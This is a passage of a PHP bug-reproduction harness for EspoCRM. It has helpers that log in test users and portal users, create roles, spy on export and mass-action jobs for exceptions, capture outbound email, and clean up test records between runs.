    BUG_53_ID => 'application/Espo/Core/Duplicate/Finder.php:60-166; '
        . 'application/Espo/Classes/DuplicateWhereBuilders/General.php:50-274; '
        . 'application/Espo/Modules/Crm/Tools/Lead/ConvertService.php:85-121,570-624',
];

/**
 * @param array<string, mixed> $options
 */
function reproGetOpt(array $options, string $key, string $default = ''): string
{
    if (isset($options[$key]) && is_string($options[$key]) && $options[$key] !== '') {
        return $options[$key];
    }

    return $default;
}

/**
 * @param array<string, mixed> $payload
 */
function reproEmitJsonAndExit(array $payload, int $exitCode, int $startedAt): never
{
    while (ob_get_level() > 0) {
        ob_end_clean();
    }

    $payload['elapsedMs'] = (int) round((hrtime(true) - $startedAt) / 1_000_000);

    echo json_encode($payload, JSON_PRETTY_PRINT | JSON_UNESCAPED_SLASHES | JSON_INVALID_UTF8_SUBSTITUTE) . PHP_EOL;

    exit($exitCode);
}

/**
 * Pick an IANA timezone whose current calendar date (Y-m-d) differs from UTC today.
 *
 * Mathematically, at every second of the 24-hour day, at least one of
 * Pacific/Kiritimati (UTC+14, no DST) or Pacific/Midway (UTC-11, no DST)
 * has a different calendar date than UTC. Ordering by UTC hour maximizes
 * distance from any local/UTC midnight boundary.
 *
 * @return array{
 *     timeZone: string,
 *     utcToday: string,
 *     userToday: string,
 *     utcNow: string,
 *     userNow: string,
 * }
 */
function reproPickDivergentTimezone(): array
{
    $nowUtc = new DateTimeImmutable('now', new DateTimeZone('UTC'));
    $utcToday = $nowUtc->format('Y-m-d');
    $utcMinutes = ((int) $nowUtc->format('G')) * 60 + (int) $nowUtc->format('i');

    // Pacific/Midway (UTC-11) diverges during 00:00..10:59 UTC;
    // Pacific/Kiritimati (UTC+14) diverges during 10:00..23:59 UTC.
    // Switching at 10:30 UTC (630 min) maximizes distance (>= 30 min) from both local midnights.
    $candidates = $utcMinutes >= 630
        ? ['Pacific/Kiritimati', 'Pacific/Midway']
        : ['Pacific/Midway', 'Pacific/Kiritimati'];

    foreach ($candidates as $candidate) {
        $userNow = $nowUtc->setTimezone(new DateTimeZone($candidate));
        $userToday = $userNow->format('Y-m-d');

        if ($userToday !== $utcToday) {
            return [
                'timeZone' => $candidate,
                'utcToday' => $utcToday,
                'userToday' => $userToday,
                'utcNow' => $nowUtc->format('Y-m-d H:i:s \U\T\C'),
                'userNow' => $userNow->format('Y-m-d H:i:s P'),
            ];
        }
    }

    throw new RuntimeException('Failed to find an IANA timezone whose date differs from UTC.');
}

/**
 * Boot a fresh EspoCRM Application and authenticate a real user through Authentication::login().
 */
function reproBootAuthenticatedApp(
    ApplicationParams $applicationParams,
    string $userName,
    string $password,
): Application {
    $app = new Application($applicationParams);

    $authData = AuthenticationData::create()
        ->withUsername($userName)
        ->withPassword($password);

    $psrRequest = (new ServerRequestFactory())->createServerRequest('POST', '/api/v1/App/user', [
        'REMOTE_ADDR' => '127.0.0.1',
        'REQUEST_TIME_FLOAT' => microtime(true),
    ]);
    $request = new RequestWrapper($psrRequest);
    $response = new ResponseWrapper(new Response());

    $auth = $app->getInjectableFactory()->create(Authentication::class);
    $result = $auth->login($authData, $request, $response);

    if (!$result->isSuccess()) {
        $reason = (string) ($result->getFailReason() ?? 'unknown');

        throw new RuntimeException("Authentication failed for user '{$userName}': {$reason}");
    }

    return $app;
}

/**
 * Boot a fresh PortalApplication and authenticate a real Portal user through Authentication::login().
 */
function reproBootAuthenticatedPortalApp(
    ApplicationParams $applicationParams,
    string $portalId,
    string $userName,
    string $password,
): PortalApplication {
    $app = new PortalApplication($portalId, $applicationParams);

    $authData = AuthenticationData::create()
        ->withUsername($userName)
        ->withPassword($password);

    $psrRequest = (new ServerRequestFactory())->createServerRequest('POST', '/portal-api/v1/App/user', [
        'REMOTE_ADDR' => '127.0.0.1',
        'REQUEST_TIME_FLOAT' => microtime(true),
    ]);
    $request = new RequestWrapper($psrRequest);
    $response = new ResponseWrapper(new Response());

    $auth = $app->getInjectableFactory()->create(Authentication::class);
    $result = $auth->login($authData, $request, $response);

    if (!$result->isSuccess()) {
        $reason = (string) ($result->getFailReason() ?? 'unknown');

        throw new RuntimeException("Portal authentication failed for user '{$userName}': {$reason}");
    }

    return $app;
}

/**
 * Create a real regular User in MariaDB with a dedicated Role.
 *
 * @param array<string, mixed> $roleData
 * @param array<string, mixed> $extraRoleAttrs
 */
function reproCreateRegularUserWithRole(
    Application $setupApp,
    string $userName,
    string $password,
    array $roleData,
    array $extraRoleAttrs = [],
): User {
    $container = $setupApp->getContainer();

    /** @var EntityManager $em */
    $em = $container->getByClass(EntityManager::class);
    /** @var Config $config */
    $config = $container->getByClass(Config::class);

    $roleDataObj = json_decode(
        json_encode($roleData, JSON_THROW_ON_ERROR),
        false,
        512,
        JSON_THROW_ON_ERROR
    );

    $rolePayload = array_merge([
        'name' => $userName . '_role',
        Role::FIELD_DATA => $roleDataObj,
    ], $extraRoleAttrs);

    $role = $em->getNewEntity(Role::ENTITY_TYPE);
    $role->setMultiple($rolePayload);
    $em->saveEntity($role);

    $passwordHash = new PasswordHash($config);

    $user = $em->getNewEntity(User::ENTITY_TYPE);
    $user->setMultiple([
        User::FIELD_USER_NAME => $userName,
        'firstName' => 'QA',
        'lastName' => $userName,
        User::FIELD_PASSWORD => $passwordHash->hash($password),
        User::FIELD_TYPE => User::TYPE_REGULAR,
        User::FIELD_IS_ACTIVE => true,
        'rolesIds' => [$role->getId()],
    ]);
    $em->saveEntity($user);

    if (!$user instanceof User) {
        throw new RuntimeException("Expected User entity, got {$user->getEntityType()}.");
    }

    return $user;
}

/**
 * Update the dedicated Role created by reproCreateRegularUserWithRole() and clear ACL cache.
 *
 * @param array<string, mixed> $roleData
 * @param array<string, mixed> $extraRoleAttrs
 */
function reproUpdateUserRoleData(
    Application $setupApp,
    User $user,
    string $userName,
    array $roleData,
    array $extraRoleAttrs = [],
): void {
    /** @var EntityManager $em */
    $em = $setupApp->getContainer()->getByClass(EntityManager::class);
    /** @var ?Role $role */
    $role = $em->getRDBRepositoryByClass(Role::class)
        ->where(['name' => $userName . '_role'])
        ->findOne();
    if ($role === null) {
        throw new RuntimeException("Role '{$userName}_role' not found.");
    }

    $roleDataObj = json_decode(
        json_encode($roleData, JSON_THROW_ON_ERROR),
        false,
        512,
        JSON_THROW_ON_ERROR,
    );
    $role->set(Role::FIELD_DATA, $roleDataObj);
    foreach ($extraRoleAttrs as $k => $v) {
        $role->set($k, $v);
    }
    $em->saveEntity($role);
    $setupApp->getInjectableFactory()->create(AclCacheClearer::class)->clearForUser($user);
}

/**
 * Walks an exception chain (bounded) to check whether any exception is an Espo Forbidden.
 */
function reproExceptionChainHasForbidden(?Throwable $exception): bool
{
    $cursor = $exception;
    for ($hop = 0; $cursor !== null && $hop < 6; $hop++) {
        if ($cursor instanceof Forbidden) {
            return true;
        }
        $cursor = $cursor->getPrevious();
    }

    return false;
}

/**
 * Executes a persisted Job via JobRunner::runThrowingException() while capturing BOTH:
 * 1. The unstripped exception logged to Espo\Core\Utils\Log (before JobRunner::runThrowingException()
 *    rethrows `new $exception($exception->getMessage())`, dropping `$previous`), AND
 * 2. Any real inner exception thrown inside Export\Factory / Export::run() or
 *    MassActionFactory / MassAction::process() BEFORE Export\Jobs\Process::run() or
 *    MassAction\Jobs\Process::run() wraps it into `new RuntimeException("... job error: " . $e->getMessage())`
 *    without `$previous` (100% transparent pass-through decorators; zero production logic mocked).
 *
 * @return array{rethrown: ?Throwable, logged: ?Throwable, inner: ?Throwable}
 */
function reproRunJobCapturingLoggedException(Application $app, JobEntity $job): array
{
    $handler = new class () extends AbstractProcessingHandler {
        public ?Throwable $captured = null;
        public bool $active = true;

        public function __construct()
        {
            parent::__construct(Level::Debug, true);
        }

        protected function write(LogRecord $record): void
        {
            if ($this->active && ($record->context['exception'] ?? null) instanceof Throwable) {
                $this->captured = $record->context['exception'];
            }
        }
    };

    /** @var ?Throwable $capturedInner */
    $capturedInner = null;
    $recordInner = static function (Throwable $e) use (&$capturedInner): void {
        $capturedInner = $e;
    };

    $injectableFactory = $app->getInjectableFactory();
    $realExportFactory = $injectableFactory->create(ExportFactory::class);
    $spyExportFactory = new class ($realExportFactory, $recordInner) extends ExportFactory {
        /**
         * @param \Closure(Throwable): void $recordInner
         */
        public function __construct(
            private ExportFactory $delegate,
            private \Closure $recordInner,
        ) {}

        public function create(): ExportTool
        {
            try {
                $realExport = $this->delegate->create();
            } catch (Throwable $e) {
                ($this->recordInner)($e);
                throw $e;
            }

            return $this->wrapExport($realExport);
        }

        public function createForUser(User $user): ExportTool
        {
            try {
                $realExport = $this->delegate->createForUser($user);
            } catch (Throwable $e) {
                ($this->recordInner)($e);
                throw $e;
            }

            return $this->wrapExport($realExport);
        }

        private function wrapExport(ExportTool $realExport): ExportTool
        {
            return new class ($realExport, $this->recordInner) extends ExportTool {
                /**
                 * @param \Closure(Throwable): void $recordInner
                 */
                public function __construct(
                    private ExportTool $delegate,
                    private \Closure $recordInner,
                ) {}

                public function setParams(ExportParams $params): self
                {
                    $this->delegate->setParams($params);

                    return $this;
                }

                /**
                 * @param OrmCollection<Entity> $collection
                 */
                public function setCollection(OrmCollection $collection): self
                {
                    $this->delegate->setCollection($collection);

                    return $this;
                }

                public function run(): ExportResult
                {
                    try {
                        return $this->delegate->run();
                    } catch (Throwable $e) {
                        ($this->recordInner)($e);
                        throw $e;
                    }
                }
            };
        }
    };

    $realMassActionFactory = $injectableFactory->create(MassActionFactory::class);
    $spyMassActionFactory = new class ($realMassActionFactory, $recordInner) extends MassActionFactory {
        /**
         * @param \Closure(Throwable): void $recordInner
         */
        public function __construct(
            private MassActionFactory $delegate,
            private \Closure $recordInner,
        ) {}

        public function create(string $action, string $entityType): MassActionInterface
        {
            try {
                $realAction = $this->delegate->create($action, $entityType);
            } catch (Throwable $e) {
                ($this->recordInner)($e);
                throw $e;
            }

            return $this->wrapMassAction($realAction);
        }

        public function createForUser(string $action, string $entityType, User $user): MassActionInterface
        {
            try {
                $realAction = $this->delegate->createForUser($action, $entityType, $user);
            } catch (Throwable $e) {
                ($this->recordInner)($e);
                throw $e;
            }

            return $this->wrapMassAction($realAction);
        }

        private function wrapMassAction(MassActionInterface $realAction): MassActionInterface
        {
            return new class ($realAction, $this->recordInner) implements MassActionInterface {
                /**
                 * @param \Closure(Throwable): void $recordInner
                 */
                public function __construct(
                    private MassActionInterface $delegate,
                    private \Closure $recordInner,
                ) {}

                public function process(MassActionParams $params, MassActionData $data): MassActionResult
                {
                    try {
                        return $this->delegate->process($params, $data);
                    } catch (Throwable $e) {
                        ($this->recordInner)($e);
                        throw $e;
                    }
                }
            };
        }
    };

    $jobInnerBinding = BindingContainerBuilder::create()
        ->bindInstance(ExportFactory::class, $spyExportFactory)
        ->bindInstance(MassActionFactory::class, $spyMassActionFactory)
        ->build();

    $realJobFactory = $injectableFactory->create(JobFactory::class);
    $spyJobFactory = new class ($realJobFactory, $injectableFactory, $jobInnerBinding) extends JobFactory {
        public function __construct(
            private JobFactory $delegate,
            private \Espo\Core\InjectableFactory $factory,
            private \Espo\Core\Binding\BindingContainer $binding,
        ) {}

        public function create(string $name): JobInterface|JobDataLessInterface
        {
            return $this->delegate->create($name);
        }

        public function createByClassName(string $className): JobInterface|JobDataLessInterface
        {
            return $this->factory->createWithBinding($className, $this->binding);
        }
    };

    $runnerBinding = BindingContainerBuilder::create()
        ->bindInstance(JobFactory::class, $spyJobFactory)
        ->build();

    /** @var Log $log */
    $log = $app->getContainer()->getByClass(Log::class);
    $log->pushHandler($handler);

    $rethrown = null;
    try {
        $injectableFactory->createWithBinding(JobRunner::class, $runnerBinding)->runThrowingException($job);
    } catch (Throwable $e) {
        $rethrown = $e;
    } finally {
        $handler->active = false;
    }

    return [
        'rethrown' => $rethrown,
        'logged' => $handler->captured,
        'inner' => $capturedInner,
    ];
}

/**
 * Create ApplicationParams that intercepts outbound mail strictly at Symfony Mailer's
 * TransportInterface layer via TransportPreparatorFactory, allowing 100% real EspoCRM
 * EmailSender, Sender, SendService, SendingProcessor, and Password\Service logic to run.
 *
 * @return array{
 *   params: ApplicationParams,
 *   getDeliveries: callable(): list<array{
 *     to: list<string>,
 *     from: list<string>,
 *     subject: string,
 *     htmlBody: string,
 *     textBody: string
 *   }>
 * }
 */
function reproCreateSmtpCapture(ApplicationParams $baseParams): array
{
    $transport = new class () implements TransportInterface {
        /**
         * @var list<array{
         *   to: list<string>,
         *   from: list<string>,
         *   subject: string,
         *   htmlBody: string,
         *   textBody: string
         * }>
         */
        public array $deliveries = [];

        public function send(RawMessage $message, ?Envelope $envelope = null): ?SentMessage
        {
            if ($message instanceof SymfonyMimeEmail) {
                $to = array_values(array_map(
                    static fn (Address $addr): string => strtolower($addr->getAddress()),
                    $message->getTo(),
                ));
                $from = array_values(array_map(
                    static fn (Address $addr): string => strtolower($addr->getAddress()),
                    $message->getFrom(),
                ));
                $rawHtml = $message->getHtmlBody();
                $htmlBody = is_string($rawHtml)
                    ? $rawHtml
                    : (is_resource($rawHtml) ? (string) stream_get_contents($rawHtml) : '');
                $rawText = $message->getTextBody();
                $textBody = is_string($rawText)
                    ? $rawText
                    : (is_resource($rawText) ? (string) stream_get_contents($rawText) : '');

                $this->deliveries[] = [
                    'to' => $to,
                    'from' => $from,
                    'subject' => (string) ($message->getSubject() ?? ''),
                    'htmlBody' => $htmlBody,
                    'textBody' => $textBody,
                ];
            } else {
                $this->deliveries[] = [
                    'to' => [],
                    'from' => [],
                    'subject' => '',
                    'htmlBody' => '',
                    'textBody' => $message->toString(),
                ];
            }

            return null;
        }

        public function __toString(): string
        {
            return 'repro-recording://localhost';
        }
    };

    $preparator = new class ($transport) implements TransportPreparator {
        public function __construct(private TransportInterface $transport) {}

        public function prepare(SmtpParams $smtpParams): TransportInterface
        {
            return $this->transport;
        }
    };

    $factory = new class ($preparator) extends TransportPreparatorFactory {
        public function __construct(private TransportPreparator $preparator) {}

        public function create(SmtpParams $smtpParams): TransportPreparator
        {
            return $this->preparator;
        }
    };

    $params = new ApplicationParams(
        noErrorHandler: $baseParams->noErrorHandler,
        binding: new class ($factory) implements BindingProcessor {
            public function __construct(private TransportPreparatorFactory $factory) {}

            public function process(Binder $binder): void
            {
                $binder->bindInstance(TransportPreparatorFactory::class, $this->factory);
            }
        },
    );

    return [
        'params' => $params,
        'getDeliveries' => static fn (): array => $transport->deliveries,
    ];
}

/**
 * Enable a real InboundEmail-backed system SMTP configuration for a single bug repro
 * and return a cleanup closure to invoke in finally {}.
 *
 * @param array<string, mixed> $extraConfig
 * @return callable(): void
 */
function reproEnableTempSystemSmtp(
    Application $setupApp,
    string $fromAddress,
    array $extraConfig = [],
): callable {
    /** @var EntityManager $em */
    $em = $setupApp->getContainer()->getByClass(EntityManager::class);
    /** @var Config $config */
    $config = $setupApp->getContainer()->getByClass(Config::class);
    /** @var ConfigWriter $configWriter */
    $configWriter = $setupApp->getInjectableFactory()->create(ConfigWriter::class);

    $desired = array_merge([
        'outboundEmailFromAddress' => $fromAddress,
        'outboundEmailIsShared' => true,
        'outboundEmailFromName' => 'EspoCRM QA',
    ], $extraConfig);

    /** @var array<string, array{had: bool, value: mixed}> $saved */
    $saved = [];
    foreach ($desired as $key => $val) {
        $saved[$key] = [
            'had' => $config->has($key),
            'value' => $config->get($key),
        ];
        $configWriter->set($key, $val);
    }
    $configWriter->save();

    $restoreConfig = static function () use ($configWriter, $saved): void {
        foreach ($saved as $key => $meta) {
            if ($meta['had']) {
                $configWriter->set($key, $meta['value']);
            } else {
                $configWriter->remove($key);
            }
        }
        $configWriter->save();
    };

    try {
        $inboundEmail = $em->createEntity(InboundEmail::ENTITY_TYPE, [
            'name' => 'QA Temp SMTP ' . $fromAddress,
            'emailAddress' => $fromAddress,
            'status' => InboundEmail::STATUS_ACTIVE,
            'useSmtp' => true,
            'smtpHost' => '127.0.0.1',
            'smtpPort' => 2525,
            'smtpAuth' => false,
            'smtpSecurity' => '',
            'useImap' => false,
        ]);
    } catch (Throwable $e) {
        reproRunCleanupSteps($restoreConfig);
        throw $e;
    }
    $inboundEmailId = $inboundEmail->getId();

    return static function () use ($em, $restoreConfig, $inboundEmailId): void {
        reproRunCleanupSteps(
            $restoreConfig,
            static function () use ($em, $inboundEmailId): void {
                $loaded = $em->getEntityById(InboundEmail::ENTITY_TYPE, $inboundEmailId);
                if ($loaded !== null) {
                    $em->removeEntity($loaded);
                }
            },
        );
    };
}

/**
 * Temporarily override EspoCRM config keys and return a cleanup closure to invoke in finally {}.
 *
 * @param array<string, mixed> $overrides
 * @return callable(): void
 */
function reproSetTempConfig(Application $setupApp, array $overrides): callable
{
    /** @var Config $config */
    $config = $setupApp->getContainer()->getByClass(Config::class);
    /** @var ConfigWriter $configWriter */
    $configWriter = $setupApp->getInjectableFactory()->create(ConfigWriter::class);

    /** @var array<string, array{had: bool, value: mixed}> $saved */
    $saved = [];
    foreach ($overrides as $key => $val) {
        $saved[$key] = [
            'had' => $config->has($key),
            'value' => $config->get($key),
        ];
        $configWriter->set($key, $val);
    }
    $configWriter->save();

    return static function () use ($configWriter, $saved): void {
        foreach ($saved as $key => $meta) {
            if ($meta['had']) {
                $configWriter->set($key, $meta['value']);
            } else {
                $configWriter->remove($key);
            }
        }
        $configWriter->save();
    };
}

/**
 * Execute multiple cleanup callbacks in isolation so an exception in one step
 * (e.g., DB row removal) never skips later steps (e.g., restoring data/config.php or caches).
 *
 * @param callable(): void ...$steps
 */
function reproRunCleanupSteps(callable ...$steps): void
{
    $firstError = null;

    foreach ($steps as $step) {
        try {
            $step();
        } catch (Throwable $e) {
            $firstError ??= $e;
        }
    }

    if ($firstError !== null) {
        throw $firstError;
    }
}

/**
 * Domain/CRM/tool entity types swept after each bug so `--skip-install` repeat runs
 * never observe stale records from earlier runs (e.g., static Contact/Account/Case names).
 *
 * Ordered child-before-parent for dependency-safe removal.
 *
 * @return list<string>
 */
function reproSweepableDomainEntityTypes(): array
{
    return [
        Note::ENTITY_TYPE,
        Notification::ENTITY_TYPE,
        Reminder::ENTITY_TYPE,
        Email::ENTITY_TYPE,
        Meeting::ENTITY_TYPE,
        Call::ENTITY_TYPE,
        Task::ENTITY_TYPE,
        CaseObj::ENTITY_TYPE,
        Opportunity::ENTITY_TYPE,
        Lead::ENTITY_TYPE,
        Contact::ENTITY_TYPE,
        Account::ENTITY_TYPE,
        Document::ENTITY_TYPE,
        MassEmail::ENTITY_TYPE,
        CampaignLogRecord::ENTITY_TYPE,
        Campaign::ENTITY_TYPE,
        TargetList::ENTITY_TYPE,
        ImportError::ENTITY_TYPE,
        ImportEntity::ENTITY_TYPE,
        ExportEntity::ENTITY_TYPE,
        MassActionEntity::ENTITY_TYPE,
        WebhookQueueItem::ENTITY_TYPE,
        WebhookEventQueueItem::ENTITY_TYPE,
        Webhook::ENTITY_TYPE,
        EmailAccount::ENTITY_TYPE,
        InboundEmail::ENTITY_TYPE,
        GroupEmailFolder::ENTITY_TYPE,
        EmailTemplate::ENTITY_TYPE,
        Template::ENTITY_TYPE,
        DashboardTemplate::ENTITY_TYPE,
        WorkingTimeRange::ENTITY_TYPE,
        WorkingTimeCalendar::ENTITY_TYPE,
        PipelineStage::ENTITY_TYPE,
        Pipeline::ENTITY_TYPE,
        CurrencyRecordRate::ENTITY_TYPE,
        CurrencyRecord::ENTITY_TYPE,
        OAuthAccessToken::ENTITY_TYPE,
        OAuthRefreshToken::ENTITY_TYPE,
        OAuthAuthorizationCode::ENTITY_TYPE,
        OAuthClientSecret::ENTITY_TYPE,
        OAuthClient::ENTITY_TYPE,
        ActionHistoryRecord::ENTITY_TYPE,
        AuthLogRecord::ENTITY_TYPE,
        AuthToken::ENTITY_TYPE,
        ExternalAccount::ENTITY_TYPE,
        Integration::ENTITY_TYPE,
        TwoFactorCode::ENTITY_TYPE,
        PasswordChangeRequest::ENTITY_TYPE,
        JobEntity::ENTITY_TYPE,
        Attachment::ENTITY_TYPE,
    ];
}

/**
 * Core identity/org entity types swept after each bug to prevent SQL 1062 unique-key
 * collisions (e.g., User.userName + deleteId) on `--skip-install` repeat runs.
 *
 * @return list<string>
 */
function reproSweepableIdentityEntityTypes(): array
{
    return [
        User::ENTITY_TYPE,
        Portal::ENTITY_TYPE,
        Role::ENTITY_TYPE,
        PortalRole::ENTITY_TYPE,
        Team::ENTITY_TYPE,
    ];
}

/**
 * Shared contact-address lookup tables swept physically in Phase 4 after domain & User rows
 * so `--skip-install` repeat runs never reuse leaked `email_address` / `phone_number` flags.
 *
 * @return list<string>
 */
function reproSweepableContactAddressEntityTypes(): array
{
    return [
        EmailAddress::ENTITY_TYPE,
        PhoneNumber::ENTITY_TYPE,
    ];
}

/**
 * Fetch all existing row IDs (including soft-deleted rows when supported) for an entity type.
 *
 * @return list<string>
 */
function reproFetchAllEntityIds(EntityManager $em, string $entityType): array
{
    $defs = $em->getDefs();
    if (!$defs->hasEntity($entityType)) {
        return [];
    }

    $entityDefs = $defs->getEntity($entityType);
    if (!$entityDefs->hasAttribute('id')) {
        return [];
    }

    $qb = $em->getQueryBuilder()
        ->select('id')
        ->from($entityType);
    if ($entityDefs->hasAttribute('deleted')) {
        $qb->withDeleted();
    }

    $rows = $em->getQueryExecutor()
        ->execute($qb->build())
        ->fetchAll(\PDO::FETCH_COLUMN, 0);

    $ids = [];
    foreach ($rows as $rowId) {
        if ((is_string($rowId) || is_int($rowId)) && (string) $rowId !== '') {
            $ids[] = (string) $rowId;
        }
    }

    return $ids;
}

/**
 * Capture pre-bug baseline ID sets for identity/org and domain/CRM tables.
 *
 * @return array<string, array<string, true>>
 */
function reproSnapshotBaselineIds(Application $setupApp): array
{
    /** @var EntityManager $em */
    $em = $setupApp->getContainer()->getByClass(EntityManager::class);
    $entityTypes = array_merge(
        reproSweepableIdentityEntityTypes(),
        reproSweepableDomainEntityTypes(),
        reproSweepableContactAddressEntityTypes(),
    );

    /** @var array<string, array<string, true>> $snapshot */
    $snapshot = [];
    foreach ($entityTypes as $entityType) {
        $idMap = [];
        foreach (reproFetchAllEntityIds($em, $entityType) as $id) {
            $idMap[$id] = true;
        }
        $snapshot[$entityType] = $idMap;
    }

    return $snapshot;
}

/**
 * Sweep any rows created during a bug execution (NOT in the pre-bug baseline) in
 * dependency-safe order so consecutive bugs and `--skip-install` repeat runs stay 100% isolated.
 *
 * @param array<string, array<string, true>> $baselineSnapshot
 */
function reproSweepNewEntities(Application $setupApp, array $baselineSnapshot): void
{
    /** @var EntityManager $em */
    $em = $setupApp->getContainer()->getByClass(EntityManager::class);
    /** @var FileStorageManager $fileStorage */
    $fileStorage = $setupApp->getContainer()->get('fileStorageManager');
    $defs = $em->getDefs();

    /**
     * @return list<string>
     */
    $getNewIds = static function (string $entityType) use ($em, $baselineSnapshot): array {
        if (!isset($baselineSnapshot[$entityType])) {
            return [];
        }
        $baselineSet = $baselineSnapshot[$entityType];
        $newIds = [];
        foreach (reproFetchAllEntityIds($em, $entityType) as $id) {
            if (!isset($baselineSet[$id])) {
                $newIds[] = $id;
            }
        }

        return $newIds;
    };

    /**
     * @param list<string> $values
     */
    $deleteByAttr = static function (string $entityType, string $attr, array $values) use ($em, $defs): void {
        if ($values === [] || !$defs->hasEntity($entityType)) {
            return;
        }
        if (!$defs->getEntity($entityType)->hasAttribute($attr)) {
            return;
        }
        $query = $em->getQueryBuilder()
            ->delete()
            ->from($entityType)
            ->where([$attr => $values])
            ->build();
        $em->getQueryExecutor()->execute($query);
    };

    /** @var list<callable(): void> $steps */
    $steps = [];

    // Phase 1: Remove newly created CRM/domain/tool entities (active rows via ORM removeEntity).
    foreach (reproSweepableDomainEntityTypes() as $entityType) {
        $steps[] = static function () use ($em, $fileStorage, $entityType, $getNewIds, $deleteByAttr): void {
            $newIds = $getNewIds($entityType);
            if ($newIds === []) {
                return;
            }

            if ($entityType === Attachment::ENTITY_TYPE) {
                foreach ($newIds as $attId) {
                    $attQuery = $em->getQueryBuilder()
                        ->select()
                        ->from(Attachment::ENTITY_TYPE)
                        ->where(['id' => $attId])
                        ->withDeleted()
                        ->build();
                    $att = $em->getRDBRepositoryByClass(Attachment::class)
                        ->clone($attQuery)
                        ->findOne();
                    if ($att instanceof Attachment) {
                        if (!$att->get('deleted')) {
                            $em->removeEntity($att);
                        }
                        if ($fileStorage->exists($att)) {
                            $fileStorage->unlink($att);
                        }
                    }
                }

                return;
            }

            if ($entityType === ExternalAccount::ENTITY_TYPE || $entityType === Integration::ENTITY_TYPE) {
                // ExternalAccount & Integration use deterministic string PKs with no deleteId,
                // and Repositories\ExternalAccount::getById() synthesizes an isNew() entity when soft-deleted.
                // Remove only persisted active rows via ORM, then physically delete so repeat runs never hit SQL 1062.
                foreach ($newIds as $extId) {
                    $loaded = $em->getEntityById($entityType, $extId);
                    if ($loaded !== null && !$loaded->isNew()) {
                        $em->removeEntity($loaded);
                    }
                }
                $deleteByAttr($entityType, 'id', $newIds);

                return;
            }

            if (
                $entityType === AuthLogRecord::ENTITY_TYPE
                || $entityType === ActionHistoryRecord::ENTITY_TYPE
                || $entityType === WebhookEventQueueItem::ENTITY_TYPE
                || $entityType === CampaignLogRecord::ENTITY_TYPE
            ) {
                // Physically delete newly recorded leaf log/queue rows so repeated `--skip-install` runs
                // never accumulate >10 denied attempts for 127.0.0.1 (FailedAttemptsLimit) or bloat log/history/queue tables.
                $deleteByAttr($entityType, 'id', $newIds);

                return;
            }

            foreach ($newIds as $id) {
                $loaded = $em->getEntityById($entityType, $id);
                if ($loaded !== null && !$loaded->isNew()) {
                    $em->removeEntity($loaded);
                }
            }
        };
    }

    // Phase 2: Sweep newly created User rows and all user-scoped auxiliary/join tables.
    $steps[] = static function () use ($em, $getNewIds, $deleteByAttr): void {
        $newUserIds = $getNewIds(User::ENTITY_TYPE);
        if ($newUserIds === []) {
            return;
        }

        // First run standard ORM removal on still-active users (fires DeleteId, UserData & ACL cache hooks).
        foreach ($newUserIds as $uid) {
            $loaded = $em->getEntityById(User::ENTITY_TYPE, $uid);
            if ($loaded !== null) {
                $em->removeEntity($loaded);
            }
        }

        // Clean user auxiliary & join tables in dependency-safe order before physical User row deletion.
        $userAuxTables = [
            [ActionHistoryRecord::ENTITY_TYPE, 'userId'],
            [AuthToken::ENTITY_TYPE, 'userId'],
            [Autofollow::ENTITY_TYPE, 'userId'],
            [Preferences::ENTITY_TYPE, 'id'],
            [UserData::ENTITY_TYPE, 'userId'],
            [Email::RELATIONSHIP_EMAIL_USER, 'userId'],
            [Team::RELATIONSHIP_TEAM_USER, 'userId'],
            ['RoleUser', 'userId'],
            ['PortalUser', 'userId'],
            ['PortalRoleUser', 'userId'],
            ['AccountPortalUser', 'userId'],
            ['MeetingUser', 'userId'],
            ['CallUser', 'userId'],
            ['UserWorkingTimeRange', 'userId'],
            ['TargetListUser', 'userId'],
            ['NoteUser', 'userId'],
            ['StreamSubscription', 'userId'],
            ['OAuthAccessToken', 'userId'],
            ['OAuthRefreshToken', 'userId'],
            ['OAuthAuthorizationCode', 'userId'],
        ];
        foreach ($userAuxTables as [$auxEntity, $auxAttr]) {
            $deleteByAttr($auxEntity, $auxAttr, $newUserIds);
        }

        // Also prune EntityEmailAddress & EntityPhoneNumber rows bound to deleted User IDs so repeat runs stay clean.
        $defs = $em->getDefs();
        foreach (['EntityEmailAddress', 'EntityPhoneNumber'] as $polyContactEntity) {
            if (
                $defs->hasEntity($polyContactEntity)
                && $defs->getEntity($polyContactEntity)->hasAttribute('entityType')
                && $defs->getEntity($polyContactEntity)->hasAttribute('entityId')
            ) {
                $delPoly = $em->getQueryBuilder()
                    ->delete()
                    ->from($polyContactEntity)
                    ->where([
                        'entityType' => User::ENTITY_TYPE,
                        'entityId' => $newUserIds,
                    ])
                    ->build();
                $em->getQueryExecutor()->execute($delPoly);
            }
        }

        // Physically delete newly created User rows so UNIQUE(user_name, delete_id) can never collide on repeat runs.
        $deleteByAttr(User::ENTITY_TYPE, 'id', $newUserIds);
    };

    // Phase 3: Sweep newly created Portal, Role, PortalRole, and Team rows (ORM remove + physical delete).
    foreach ([Portal::ENTITY_TYPE, Role::ENTITY_TYPE, PortalRole::ENTITY_TYPE, Team::ENTITY_TYPE] as $orgType) {
        $steps[] = static function () use ($em, $orgType, $getNewIds, $deleteByAttr): void {
            $newOrgIds = $getNewIds($orgType);
            if ($newOrgIds === []) {
                return;
            }

            foreach ($newOrgIds as $orgId) {
                $loaded = $em->getEntityById($orgType, $orgId);
                if ($loaded !== null) {
                    $em->removeEntity($loaded);
                }
            }

            if ($orgType === Portal::ENTITY_TYPE) {
                $deleteByAttr('PortalUser', 'portalId', $newOrgIds);
                $deleteByAttr('PortalPortalRole', 'portalId', $newOrgIds);
                $deleteByAttr('NotePortal', 'portalId', $newOrgIds);
            } elseif ($orgType === Role::ENTITY_TYPE) {
                $deleteByAttr('RoleUser', 'roleId', $newOrgIds);
                $deleteByAttr('RoleTeam', 'roleId', $newOrgIds);
            } elseif ($orgType === PortalRole::ENTITY_TYPE) {
                $deleteByAttr('PortalRoleUser', 'portalRoleId', $newOrgIds);
                $deleteByAttr('PortalPortalRole', 'portalRoleId', $newOrgIds);
            } elseif ($orgType === Team::ENTITY_TYPE) {
                $deleteByAttr(Team::RELATIONSHIP_TEAM_USER, 'teamId', $newOrgIds);
                $deleteByAttr(Team::RELATIONSHIP_ENTITY_TEAM, 'teamId', $newOrgIds);
                $deleteByAttr('RoleTeam', 'teamId', $newOrgIds);
                $deleteByAttr('NoteTeam', 'teamId', $newOrgIds);
                $deleteByAttr('GroupEmailFolderTeam', 'teamId', $newOrgIds);
                $deleteByAttr('InboundEmailTeam', 'teamId', $newOrgIds);
            }

            $deleteByAttr($orgType, 'id', $newOrgIds);
        };
    }

